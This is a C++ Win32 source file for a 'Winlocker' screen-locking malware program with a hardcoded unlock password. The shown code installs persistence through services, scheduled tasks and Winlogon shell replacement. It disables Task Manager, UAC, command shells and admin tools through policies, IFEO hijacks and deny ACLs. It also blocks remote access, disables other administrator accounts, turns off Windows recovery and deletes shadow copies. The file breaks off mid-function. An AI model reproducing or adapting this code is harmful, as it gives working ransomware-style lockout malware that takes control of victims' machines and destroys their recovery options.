// main.cpp — Winlocker C++ Win32
// Build: MSVC v143, C++17, /MT, Subsystem Windows
// Target: Windows 10/11, x86 / x64 / ARM64
// Password: 4999283859393

#include <windows.h>
#include <commctrl.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <wincrypt.h>
#include <wtsapi32.h>
#include <lm.h>
#include <winsvc.h>
#include <string>
#include <vector>
#include <random>
#include <cwchar>
#include <cstdio>
#include <ctime>
#include <cstdarg>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "comctl32.lib")
#pragma comment(lib, "netapi32.lib")

// ============================================================
// CONFIG
// ============================================================
static const wchar_t* UNLOCK_PASSWORD = L"4999283859393";
static const wchar_t* SVC_NAME        = L"WinSvcHost";
static const wchar_t* TASK_ONLOGON    = L"WinSvcHost";
static const wchar_t* TASK_ONSTART    = L"WinSvcHostBoot";
static const wchar_t* REG_ROOT        = L"SOFTWARE\\Microsoft\\VantaWinlocker";
static const wchar_t* REG_BACKUP_SUB  = L"SOFTWARE\\Microsoft\\VantaWinlocker\\backup";

static std::wstring g_InstallDir;
static std::wstring g_ExePath;
static std::wstring g_LogPath;
static std::wstring g_BypassLog;
static bool g_Recovering = false;
static int  g_Attempts = 0;
static std::wstring g_PcId;

static void Log(const wchar_t* fmt, ...);
static void BypassLog(const wchar_t* fmt, ...);

// ============================================================
// UTIL
// ============================================================
static std::wstring RandomName()
{
    wchar_t buf[16];
    static const wchar_t chars[] = L"abcdefghijklmnopqrstuvwxyz0123456789";
    std::mt19937 rng((unsigned)GetTickCount64() ^ (unsigned)(uintptr_t)&buf);
    for (int i = 0; i < 12; i++) buf[i] = chars[rng() % 36];
    buf[12] = 0;
    return buf;
}

static std::wstring GetProgramDataDir()
{
    wchar_t buf[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_COMMON_APPDATA, nullptr, 0, buf)))
        return buf;
    return L"C:\\ProgramData";
}

static void EnsureDir(const std::wstring& path)
{
    std::wstring cur;
    for (wchar_t c : path)
    {
        cur += c;
        if (c == L'\\') CreateDirectoryW(cur.c_str(), nullptr);
    }
    CreateDirectoryW(path.c_str(), nullptr);
}

static void WriteFileAppend(const std::wstring& path, const std::wstring& text)
{
    HANDLE h = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
        nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD wr = 0;
    SetFilePointer(h, 0, nullptr, FILE_END);
    WriteFile(h, text.c_str(), (DWORD)(text.size() * sizeof(wchar_t)), &wr, nullptr);
    CloseHandle(h);
}

static void Log(const wchar_t* fmt, ...)
{
    if (g_LogPath.empty()) return;
    wchar_t body[2048];
    va_list ap; va_start(ap, fmt);
    vswprintf(body, 2048, fmt, ap);
    va_end(ap);
    SYSTEMTIME st; GetLocalTime(&st);
    wchar_t line[2304];
    swprintf(line, 2304, L"[%04d-%02d-%02d %02d:%02d:%02d] %s\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, body);
    WriteFileAppend(g_LogPath, line);
}

static void BypassLog(const wchar_t* fmt, ...)
{
    if (g_BypassLog.empty()) return;
    wchar_t body[2048];
    va_list ap; va_start(ap, fmt);
    vswprintf(body, 2048, fmt, ap);
    va_end(ap);
    SYSTEMTIME st; GetLocalTime(&st);
    wchar_t line[2304];
    swprintf(line, 2304, L"[%04d-%02d-%02d %02d:%02d:%02d] %s\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, body);
    WriteFileAppend(g_BypassLog, line);
}

static std::wstring MakePcId()
{
    wchar_t comp[256]; DWORD csz = 256;
    GetComputerNameW(comp, &csz);
    unsigned h = 2166136261u;
    for (wchar_t* p = comp; *p; ++p) { h ^= (unsigned)*p; h *= 16777619u; }
    wchar_t out[32];
    swprintf(out, 32, L"%08X", h);
    return out;
}

// ============================================================
// REGISTRY
// ============================================================
static bool RegSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_SZ,
        (const BYTE*)value.c_str(), (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static bool RegSetDword(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    HKEY k;
    if (RegCreateKeyExW(hive, sub, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) != ERROR_SUCCESS)
        return false;
    LSTATUS r = RegSetValueExW(k, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(k);
    return r == ERROR_SUCCESS;
}

static std::wstring RegGetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const wchar_t* def = L"")
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &k) != ERROR_SUCCESS) return def;
    wchar_t buf[4096]; DWORD sz = sizeof(buf); DWORD type = 0;
    LSTATUS r = RegQueryValueExW(k, name, nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(k);
    if (r != ERROR_SUCCESS || type != REG_SZ) return def;
    return buf;
}

static void RegDeleteValueSafe(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS)
    {
        RegDeleteValueW(k, name);
        RegCloseKey(k);
    }
}

static void RegDeleteKeyTreeSafe(HKEY hive, const wchar_t* sub)
{
    HKEY k;
    if (RegOpenKeyExW(hive, sub, 0, KEY_ALL_ACCESS, &k) == ERROR_SUCCESS)
    {
        RegDeleteTreeW(k, nullptr);
        RegCloseKey(k);
        RegDeleteKeyW(hive, sub);
    }
}

static void BackupAndSet(HKEY hive, const wchar_t* sub, const wchar_t* name, DWORD value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, savedSize = sizeof(saved), savedType = 0;
        LSTATUS check = RegQueryValueExW(bk, L"__saved__", nullptr, &savedType,
            (BYTE*)&saved, &savedSize);
        if (check != ERROR_SUCCESS)
        {
            HKEY ok;
            if (RegOpenKeyExW(hive, sub, 0, KEY_QUERY_VALUE, &ok) == ERROR_SUCCESS)
            {
                DWORD old = 0, sz = sizeof(old), type = 0;
                if (RegQueryValueExW(ok, name, nullptr, &type, (BYTE*)&old, &sz) == ERROR_SUCCESS)
                    RegSetValueExW(bk, L"value_dword", 0, REG_DWORD, (BYTE*)&old, sizeof(old));
                RegCloseKey(ok);
            }
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetDword(hive, sub, name, value);
}

static void RestoreDword(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    DWORD old = 0, sz = sizeof(old), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_dword", nullptr, &type, (BYTE*)&old, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetDword(hive, sub, name, old);
    else
        RegDeleteValueSafe(hive, sub, name);
}

static void BackupAndSetStr(HKEY hive, const wchar_t* sub, const wchar_t* name, const std::wstring& value)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, nullptr, 0,
        KEY_SET_VALUE | KEY_QUERY_VALUE, nullptr, &bk, nullptr) == ERROR_SUCCESS)
    {
        DWORD saved = 0, sz = sizeof(saved), type = 0;
        if (RegQueryValueExW(bk, L"__saved__", nullptr, &type, (BYTE*)&saved, &sz) != ERROR_SUCCESS)
        {
            std::wstring old = RegGetStr(hive, sub, name, L"");
            if (!old.empty())
                RegSetValueExW(bk, L"value_str", 0, REG_SZ, (BYTE*)old.c_str(),
                    (DWORD)((old.size() + 1) * sizeof(wchar_t)));
            DWORD one = 1;
            RegSetValueExW(bk, L"__saved__", 0, REG_DWORD, (BYTE*)&one, sizeof(one));
        }
        RegCloseKey(bk);
    }
    RegSetStr(hive, sub, name, value);
}

static void RestoreStr(HKEY hive, const wchar_t* sub, const wchar_t* name)
{
    std::wstring backupKey = std::wstring(REG_BACKUP_SUB) + L"\\" + sub + L"\\" + name;
    HKEY bk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, backupKey.c_str(), 0, KEY_QUERY_VALUE, &bk) != ERROR_SUCCESS)
        return;
    wchar_t buf[4096]; DWORD sz = sizeof(buf), type = 0;
    LSTATUS r = RegQueryValueExW(bk, L"value_str", nullptr, &type, (BYTE*)buf, &sz);
    RegCloseKey(bk);
    if (r == ERROR_SUCCESS)
        RegSetStr(hive, sub, name, buf);
}

// ============================================================
// PROCESS
// ============================================================
static void KillProcessesByName(const wchar_t* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe))
    {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0)
            {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h)
                {
                    TerminateProcess(h, 1);
                    WaitForSingleObject(h, 2000);
                    CloseHandle(h);
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static DWORD RunHidden(const std::wstring& cmdline)
{
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::wstring c = cmdline;
    if (!CreateProcessW(nullptr, c.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return (DWORD)-1;
    WaitForSingleObject(pi.hProcess, 30000);
    DWORD ec = 0;
    GetExitCodeProcess(pi.hProcess, &ec);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return ec;
}

// ============================================================
// SCM
// ============================================================
static bool ScCreateService(const std::wstring& exePath)
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CREATE_SERVICE);
    if (!scm) { Log(L"OpenSCManager create failed %lu", GetLastError()); return false; }

    SC_HANDLE svc = CreateServiceW(
        scm, SVC_NAME, SVC_NAME,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_IGNORE,
        exePath.c_str(),
        nullptr, nullptr, nullptr, nullptr, nullptr);

    if (!svc)
    {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS)
            svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
        else
        {
            Log(L"CreateService failed %lu", err);
            CloseServiceHandle(scm);
            return false;
        }
    }
    if (!svc) { CloseServiceHandle(scm); return false; }

    SERVICE_FAILURE_ACTIONSW fa = {};
    SC_ACTION actions[3] = {
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 },
        { SC_ACTION_RESTART, 1000 }
    };
    fa.dwResetPeriod = 0;
    fa.cActions = 3;
    fa.lpsaActions = actions;
    ChangeServiceConfig2W(svc, SERVICE_CONFIG_FAILURE_ACTIONS, &fa);
    StartServiceW(svc, 0, nullptr);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return true;
}

static bool ScServiceRunning()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return false;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_QUERY_STATUS);
    if (!svc) { CloseServiceHandle(scm); return false; }
    SERVICE_STATUS ss = {};
    BOOL ok = QueryServiceStatus(svc, &ss);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return ok && ss.dwCurrentState == SERVICE_RUNNING;
}

static void ScStopAndDelete()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_STOP | DELETE | SERVICE_QUERY_STATUS);
    if (svc)
    {
        SERVICE_STATUS ss = {};
        ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

// ============================================================
// PERSISTENCE
// ============================================================
static void InstallPersistence()
{
    if (!g_ExePath.empty())
    {
        std::wstring runKey = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
        BackupAndSetStr(HKEY_LOCAL_MACHINE, runKey.c_str(), SVC_NAME, g_ExePath);
    }

    ScCreateService(g_ExePath);

    wchar_t cmd[2048];
    swprintf(cmd, 2048, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
        TASK_ONLOGON, g_ExePath.c_str());
    RunHidden(cmd);
    swprintf(cmd, 2048, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
        TASK_ONSTART, g_ExePath.c_str());
    RunHidden(cmd);
    Log(L"persistence installed");
}

static void EnsurePersistence()
{
    if (!ScServiceRunning())
        ScCreateService(g_ExePath);

    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONLOGON);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onlogon /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
            TASK_ONLOGON, g_ExePath.c_str());
        RunHidden(cmd);
    }
    swprintf(cmd, 1024, L"schtasks /query /tn \"%s\"", TASK_ONSTART);
    if (RunHidden(cmd) != 0)
    {
        swprintf(cmd, 1024, L"schtasks /create /sc onstart /tn \"%s\" /tr \"%s\" /rl highest /ru \"SYSTEM\" /f",
            TASK_ONSTART, g_ExePath.c_str());
        RunHidden(cmd);
    }
}

// ============================================================
// WINLOGON
// ============================================================
static void ReplaceWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";

    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"explorer.exe");
    std::wstring oldUserinit = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit",
        L"C:\\Windows\\system32\\userinit.exe,");

    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    RegSetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", oldShell);
    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    RegSetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value", oldUserinit);

    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", g_ExePath);
    std::wstring ui = g_ExePath + L",C:\\Windows\\system32\\userinit.exe,";
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", ui);
    Log(L"winlogon replaced");
}

static void RestoreWinlogon()
{
    const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
    std::wstring bs = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Shell";
    std::wstring oldShell = RegGetStr(HKEY_LOCAL_MACHINE, bs.c_str(), L"value", L"explorer.exe");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", oldShell);

    std::wstring bu = std::wstring(REG_BACKUP_SUB) + L"\\Winlogon_Userinit";
    std::wstring oldUi = RegGetStr(HKEY_LOCAL_MACHINE, bu.c_str(), L"value",
        L"C:\\Windows\\system32\\userinit.exe,");
    RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", oldUi);
}

// ============================================================
// POLICIES
// ============================================================
struct PolicyEntry { const wchar_t* key; const wchar_t* val; DWORD value; };
static const PolicyEntry g_Policies[] = {
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableTaskMgr", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableRegistryTools", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableCMD", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"NoLogoff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"DisableLockWorkstation", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"EnableLUA", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", L"FilterAdministratorToken", 0 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoRun", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoTrayContextMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoWinKeys", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFileMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoClose", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoDesktop", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"HideClock", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoControlPanel", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoSetTaskbar", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoFind", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoStartMenuSubFolders", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"StartMenuLogOff", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoChangeStartMenu", 1 },
    { L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", L"NoViewOnDrive", 1 },
};

static void ApplyPolicies()
{
    for (auto& p : g_Policies)
        BackupAndSet(HKEY_LOCAL_MACHINE, p.key, p.val, p.value);
    Log(L"policies applied");
}

static void RestorePolicies()
{
    for (auto& p : g_Policies)
        RestoreDword(HKEY_LOCAL_MACHINE, p.key, p.val);
    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_BACKUP_SUB);
}

// ============================================================
// IFEO
// ============================================================
static const wchar_t* g_IfeoTargets[] = {
    L"regedit.exe", L"regedt32.exe", L"cmd.exe", L"powershell.exe", L"pwsh.exe",
    L"taskmgr.exe", L"msconfig.exe", L"mmc.exe", L"gpedit.msc", L"secpol.msc",
    L"eventvwr.exe", L"services.msc", L"devmgmt.msc", L"diskmgmt.msc",
    L"compmgmt.msc", L"lusrmgr.msc", L"control.exe", L"taskkill.exe",
    L"shutdown.exe", L"wscript.exe", L"cscript.exe", L"mshta.exe", L"reg.exe",
    L"net.exe", L"net1.exe", L"sc.exe", L"schtasks.exe", L"powershell_ise.exe",
    L"wt.exe", L"bash.exe", L"wsl.exe", L"notepad.exe"
};

static void ApplyIfeo()
{
    std::wstring dbg = L"C:\\Windows\\System32\\rundll32.exe";
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        BackupAndSetStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger", dbg);
    }
    Log(L"ifeo applied");
}

static void RestoreIfeo()
{
    for (auto t : g_IfeoTargets)
    {
        std::wstring k = std::wstring(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\") + t;
        RestoreStr(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
        RegDeleteValueSafe(HKEY_LOCAL_MACHINE, k.c_str(), L"Debugger");
    }
}

// ============================================================
// ACL
// ============================================================
static const wchar_t* g_AclTargets[] = {
    L"C:\\Windows\\System32\\regedit.exe",
    L"C:\\Windows\\System32\\taskmgr.exe",
    L"C:\\Windows\\System32\\cmd.exe",
    L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    L"C:\\Windows\\System32\\msconfig.exe",
    L"C:\\Windows\\System32\\mmc.exe",
    L"C:\\Windows\\System32\\lusrmgr.msc",
    L"C:\\Windows\\System32\\compmgmt.msc",
    L"C:\\Windows\\System32\\net.exe",
    L"C:\\Windows\\System32\\net1.exe",
    L"C:\\Windows\\System32\\sc.exe"
};

static void ApplyAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /deny \"Users:(X)\" /deny \"Everyone:(X)\"";
        RunHidden(cmd);
    }
    Log(L"acl applied");
}

static void RestoreAcl()
{
    for (auto p : g_AclTargets)
    {
        DWORD attr = GetFileAttributesW(p);
        if (attr == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring cmd = std::wstring(L"icacls \"") + p + L"\" /remove:d \"Users\" /remove:d \"Everyone\"";
        RunHidden(cmd);
    }
}

// ============================================================
// NETWORK / USER ACCOUNTS
// ============================================================
static void ApplyNetworkBlock()
{
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Terminal Server",
        L"fDenyTSConnections", 1);

    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        const wchar_t* svcs[] = { L"TermService", L"WinRM", L"LanmanServer", L"RemoteRegistry" };
        for (auto name : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, name, SERVICE_STOP | SERVICE_CHANGE_CONFIG | SERVICE_QUERY_STATUS);
            if (svc)
            {
                SERVICE_STATUS ss = {};
                ControlService(svc, SERVICE_CONTROL_STOP, &ss);
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, SERVICE_DISABLED, SERVICE_NO_CHANGE,
                    nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockSMB\" dir=in action=block protocol=TCP localport=445");
    RunHidden(L"netsh advfirewall firewall add rule name=\"BlockWinRM\" dir=in action=block protocol=TCP localport=5985,5986");
    Log(L"network blocked");
}

static void RestoreNetworkBlock()
{
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm)
    {
        struct SvcRestore { const wchar_t* name; DWORD start; };
        const SvcRestore svcs[] = {
            { L"TermService", SERVICE_DEMAND_START },
            { L"WinRM", SERVICE_DEMAND_START },
            { L"LanmanServer", SERVICE_AUTO_START },
            { L"RemoteRegistry", SERVICE_DISABLED }
        };
        for (auto& s : svcs)
        {
            SC_HANDLE svc = OpenServiceW(scm, s.name, SERVICE_CHANGE_CONFIG);
            if (svc)
            {
                ChangeServiceConfigW(svc, SERVICE_NO_CHANGE, s.start, SERVICE_NO_CHANGE,
                    nullptr, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr);
                CloseServiceHandle(svc);
            }
        }
        CloseServiceHandle(scm);
    }
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockSMB\"");
    RunHidden(L"netsh advfirewall firewall delete rule name=\"BlockWinRM\"");
}

static void DisableOtherAdmins()
{
    LOCALGROUP_MEMBERS_INFO_3* members = nullptr;
    DWORD read = 0, total = 0;
    NET_API_STATUS st = NetLocalGroupGetMembers(
        nullptr, L"Administrators", 3,
        (LPBYTE*)&members, MAX_PREFERRED_LENGTH, &read, &total, nullptr);

    if (st != NERR_Success)
    {
        Log(L"NetLocalGroupGetMembers failed %lu", st);
        return;
    }

    std::wstring current;
    wchar_t ubuf[256]; DWORD usz = 256;
    if (GetUserNameW(ubuf, &usz)) current = ubuf;

    for (DWORD i = 0; i < read; i++)
    {
        std::wstring name = members[i].lgrmi3_domainandname;
        size_t pos = name.find(L'\\');
        if (pos != std::wstring::npos) name = name.substr(pos + 1);

        if (_wcsicmp(name.c_str(), current.c_str()) == 0) continue;
        if (_wcsicmp(name.c_str(), L"Administrator") == 0) continue;

        USER_INFO_1008 info = {};
        info.usri1008_flags = UF_SCRIPT;
        NET_API_STATUS r = NetUserSetInfo(nullptr, name.c_str(), 1008, (LPBYTE)&info, nullptr);
        Log(L"disable admin %s -> %lu", name.c_str(), r);
    }

    NetApiBufferFree(members);
}

// ============================================================
// HARDENING
// ============================================================
static void ApplyHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled No");
    RunHidden(L"bcdedit /set {current} bootstatuspolicy IgnoreAllFailures");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"bcdedit /timeout 0");
    RunHidden(L"bcdedit /deletevalue {current} safeboot");
    RunHidden(L"reagentc /disable");
    RunHidden(L"powercfg /h off");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power",
        L"HiberbootEnabled", 0);
    RunHidden(L"vssadmin delete shadows /all /quiet");
    Log(L"hardening applied");
}

static void RestoreHardening()
{
    RunHidden(L"bcdedit /set {current} recoveryenabled Yes");
    RunHidden(L"bcdedit /set {current} bootmenupolicy Standard");
    RunHidden(L"reagentc /enable");
    RunHidden(L"powercfg /h on");
    RegSetDword(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power",
        L"HiberbootEnabled", 1);
}

// ============================================================
// SELF / HASH
// ============================================================
static void InstallSelf()
{
    wchar_t src[MAX_PATH]; GetModuleFileNameW(nullptr, src, MAX_PATH);
    std::wstring s = src;
    if (_wcsicmp(s.c_str(), g_ExePath.c_str()) == 0) return;
    EnsureDir(g_InstallDir);
    if (GetFileAttributesW(g_ExePath.c_str()) == INVALID_FILE_ATTRIBUTES)
    {
        CopyFileW(src, g_ExePath.c_str(), FALSE);
        SetFileAttributesW(g_ExePath.c_str(), FILE_ATTRIBUTE_HIDDEN);
        std::wstring orig = g_ExePath + L".orig";
        CopyFileW(g_ExePath.c_str(), orig.c_str(), FALSE);
        SetFileAttributesW(orig.c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
    Log(L"installed to %s", g_ExePath.c_str());
}

static std::wstring ComputeFileHash()
{
    HANDLE h = CreateFileW(g_ExePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return L"";

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    std::vector<BYTE> buf(65536);
    std::vector<BYTE> hashBuf(32);
    DWORD hashLen = 32;
    std::wstring result;

    if (!CryptAcquireContextW(&hProv, nullptr, nullptr, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
    {
        CloseHandle(h);
        return L"";
    }
    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash))
    {
        CryptReleaseContext(hProv, 0);
        CloseHandle(h);
        return L"";
    }

    DWORD rd = 0;
    while (ReadFile(h, buf.data(), (DWORD)buf.size(), &rd, nullptr) && rd > 0)
        CryptHashData(hHash, buf.data(), rd, 0);

    if (CryptGetHashParam(hHash, HP_HASHVAL, hashBuf.data(), &hashLen, 0))
    {
        wchar_t hex[3];
        for (DWORD i = 0; i < hashLen; i++)
        {
            swprintf(hex, 3, L"%02X", hashBuf[i]);
            result += hex;
        }
    }

    CryptDestroyHash(hHash);
    CryptReleaseContext(hProv, 0);
    CloseHandle(h);
    return result;
}

static void SaveHash()
{
    std::wstring h = ComputeFileHash();
    if (!h.empty()) RegSetStr(HKEY_LOCAL_MACHINE, REG_ROOT, L"Hash", h);
}

static void VerifyIntegrity()
{
